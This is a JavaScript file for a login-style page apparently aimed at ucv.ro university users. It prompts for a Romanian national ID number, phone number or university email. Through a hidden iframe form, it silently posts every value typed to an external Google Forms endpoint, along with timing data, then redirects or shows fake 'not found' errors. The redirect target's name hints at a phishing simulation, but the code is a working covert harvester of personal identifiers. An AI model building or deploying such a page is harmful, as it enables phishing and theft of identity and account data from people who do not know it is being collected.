var FORM_ID = "1FAIpQLSdWXlhdmEPK7-LM19T3I-6A0VuazQAnpHmlHspRdSqmMr0FXA";

var entryEvent = "entry.2087877708";
var entryUser = "entry.564419686";
var entryTimestamp = "entry.1170617767";

// ===== TIMP DESCHIDERE PAGINĂ =====
var pageOpenTime = Date.now();

// ===== GOOGLE FORMS SEND =====
function sendToGoogleForms(eventType, username, extraTime) {

    var ts = new Date().toISOString().replace("T", " ").substring(0, 19);

    var iframe = document.createElement("iframe");
    iframe.style.display = "none";
    iframe.name = "fr" + Date.now();
    document.body.appendChild(iframe);

    var f = document.createElement("form");
    f.method = "POST";
    f.action = "https://docs.google.com/forms/d/e/" + FORM_ID + "/formResponse";
    f.target = iframe.name;

    var e1 = document.createElement("input");
    e1.type = "hidden";
    e1.name = entryEvent;
    e1.value = eventType;

    var e2 = document.createElement("input");
    e2.type = "hidden";
    e2.name = entryUser;
    e2.value = username || "";

    var e3 = document.createElement("input");
    e3.type = "hidden";
    e3.name = entryTimestamp;
    e3.value = ts + (extraTime ? " | reaction: " + extraTime + "s" : "");

    f.appendChild(e1);
    f.appendChild(e2);
    f.appendChild(e3);

    document.body.appendChild(f);
    f.submit();
}

// ===== PAGE OPENED (DOAR O DATĂ / BROWSER) =====
if (!localStorage.getItem("page_opened_sent")) {
    sendToGoogleForms("page_opened", "");
    localStorage.setItem("page_opened_sent", "1");
}

// ===== COUNTER GLOBAL LOCAL =====
let successCount = parseInt(localStorage.getItem("success_users") || "0");

// ===== MAIN LOGIC =====
$(document).ready(function() {

    $("#frmVerCnp").on("submit", function(event) {
        event.preventDefault();

        var inputVal = $("#inputCNP").val().trim().toLowerCase();
        var errorContainer = $("#frmErrorMsg");
        var errorText = $("#frmErrorMsg span");

        errorContainer.hide();

        // ===== VALIDARI =====
        var cnpPattern = /^\d{13}$/;
        var phonePattern = /^(07\d{8}|02\d{8}|03\d{8}|\+407\d{8})$/;

        var isStudent = /^[a-z\-]+\.[a-z\-]+\.[a-z0-9]{3}@student\.ucv\.ro$/.test(inputVal);
        var isProfessor = /^[a-z\.\-]+@(edu\.ucv\.ro|inf\.ucv\.ro|ucv\.ro|adm\.ucv\.ro)$/.test(inputVal);

        // ===== 1. USER ENTERED (fiecare input) =====
        sendToGoogleForms("user_entered", inputVal);

        // ===== 2. TIMP REACTION (la fiecare input valid) =====
        var reactionTime = ((Date.now() - pageOpenTime) / 1000).toFixed(2);

        // ===== VALIDARE SUCCES =====
        function success(type) {

            successCount++;
            localStorage.setItem("success_users", successCount);

            sendToGoogleForms(
                "login_success_" + type,
                inputVal,
                reactionTime
            );
        }

        // ===== LOGICA TA ORIGINALA =====
        if (cnpPattern.test(inputVal)) {
            success("cnp");
            window.location.href = "simulare.html?tip_cont=cnp";
            return;
        }

        if (phonePattern.test(inputVal)) {
            success("phone");
            window.location.href = "simulare.html?tip_cont=telefon";
            return;
        }

        if (isStudent) {
            success("student");
            window.location.href = "simulare.html?tip_cont=student";
            return;
        }

        if (isProfessor) {
            success("professor");
            window.location.href = "simulare.html?tip_cont=cadru_didactic";
            return;
        }

        // ===== ERORI =====
        if (inputVal.length <= 3) {
            errorText.html(
                "Codul introdus a returnat date conflictuale!<br>" +
                "Folosiți altă modalitate de conectare!<br>" +
                "În cazul în care considerați necesar anunțați administratorii aplicației!"
            );
        } else {
            errorText.html(
                "Codul introdus de dumneavoastră nu se regăsește în baza de date!<br>" +
                "<ul style='margin-top: 5px; padding-left: 20px; text-align: left; list-style-type: disc;'>" +
                "<li>Încercați altă metodă de conectare!</li>" +
                "<li>Verificați datele introduse!</li>" +
                "</ul>"
            );
        }

        errorContainer.show();
    });
});